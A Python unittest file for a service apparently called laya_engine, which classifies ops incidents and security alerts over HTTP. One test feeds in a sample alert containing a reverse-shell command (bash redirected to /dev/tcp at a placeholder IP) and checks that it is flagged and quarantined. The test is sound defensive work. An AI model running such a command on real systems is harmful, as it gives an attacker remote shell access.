"""Unit and HTTP integration tests for laya_engine."""

from __future__ import annotations

import json
import os
import threading
import unittest
import urllib.error
import urllib.request

os.environ["LAYA_QUIET_LOGS"] = "true"

from laya_engine.backends import HeuristicBackend, create_backend
from laya_engine.schemas import sanitize_digest
from laya_engine.server import create_server


class TestLayaEngineServer(unittest.TestCase):
    @classmethod
    def setUpClass(cls) -> None:
        cls.server = create_server(host="127.0.0.1", port=0, backend=HeuristicBackend())
        cls.port = cls.server.server_address[1]
        cls.base_url = f"http://127.0.0.1:{cls.port}"
        cls.thread = threading.Thread(target=cls.server.serve_forever, daemon=True)
        cls.thread.start()

    @classmethod
    def tearDownClass(cls) -> None:
        cls.server.shutdown()
        cls.server.server_close()
        cls.thread.join(timeout=2)

    def _request(self, method: str, path: str, body: dict | None = None) -> tuple[int, dict]:
        data = json.dumps(body).encode("utf-8") if body is not None else None
        headers = {"Content-Type": "application/json"} if data is not None else {}
        req = urllib.request.Request(self.base_url + path, data=data, headers=headers, method=method)
        try:
            with urllib.request.urlopen(req, timeout=5) as resp:
                return resp.status, json.loads(resp.read().decode("utf-8"))
        except urllib.error.HTTPError as err:
            return err.code, json.loads(err.read().decode("utf-8"))

    def test_health_and_ready(self) -> None:
        code, payload = self._request("GET", "/healthz")
        self.assertEqual(code, 200)
        self.assertEqual(payload["status"], "ok")

        code, payload = self._request("GET", "/readyz")
        self.assertEqual(code, 200)
        self.assertEqual(payload["backend"], "heuristic")

    def test_ops_bad_rollout_decision(self) -> None:
        code, payload = self._request(
            "POST",
            "/v1/decide/ops",
            {"digest": "ns=payments deploy=checkout reason=CrashLoopBackOff rollout_age_sec=120 restarts=4"},
        )
        self.assertEqual(code, 200)
        ans = payload["answers"]
        self.assertEqual(ans["root_cause"]["choice"], "bad_rollout")
        self.assertEqual(ans["recommended_action"]["choice"], "rollback_revision")
        self.assertGreaterEqual(ans["auto_safe"]["noul"], 0.85)

    def test_ops_oom_decision(self) -> None:
        code, payload = self._request(
            "POST",
            "/v1/decide/ops",
            {"digest": "ns=search pod=indexer-0 reason=OOMKilled exit_code=137 restarts=3"},
        )
        self.assertEqual(code, 200)
        ans = payload["answers"]
        self.assertEqual(ans["root_cause"]["choice"], "resource_exhaustion")
        self.assertEqual(ans["recommended_action"]["choice"], "restart_pod")

    def test_security_reverse_shell_decision(self) -> None:
        code, payload = self._request(
            "POST",
            "/v1/decide/security",
            {"digest": "rule=Terminal shell in container ns=web pod=api-7b proc=bash -i >& /dev/tcp/198.51.100.2/4444"},
        )
        self.assertEqual(code, 200)
        ans = payload["answers"]
        self.assertEqual(ans["threat_class"]["choice"], "reverse_shell_c2")
        self.assertEqual(ans["containment_action"]["choice"], "network_quarantine")
        self.assertGreaterEqual(ans["is_true_positive"]["noul"], 0.90)

    def test_security_benign_noise_suppressed(self) -> None:
        code, payload = self._request(
            "POST",
            "/v1/decide/security",
            {"digest": "rule=Launch Package Management Process in Container ns=ci pod=init-container proc=apt-get update"},
        )
        self.assertEqual(code, 200)
        ans = payload["answers"]
        self.assertEqual(ans["threat_class"]["choice"], "benign_noise")
        self.assertEqual(ans["containment_action"]["choice"], "suppress")
        self.assertLess(ans["is_true_positive"]["noul"], 0.25)

    def test_invalid_payloads_rejected(self) -> None:
        code, _ = self._request("POST", "/v1/decide/ops", {})
        self.assertEqual(code, 400)
        code, _ = self._request("POST", "/v1/decide/unknown", {"digest": "x"})
        self.assertEqual(code, 404)

    def test_sanitize_digest_truncates_and_strips_control_chars(self) -> None:
        raw = "a\x00b\x07" + ("x" * 2000)
        cleaned = sanitize_digest(raw, max_chars=100)
        self.assertNotIn("\x00", cleaned)
        self.assertNotIn("\x07", cleaned)
        self.assertTrue(cleaned.endswith("[truncated]"))
        self.assertLessEqual(len(cleaned), 120)

    def test_factory_unknown_backend(self) -> None:
        with self.assertRaises(ValueError):
            create_backend("nonexistent")


if __name__ == "__main__":
    unittest.main()
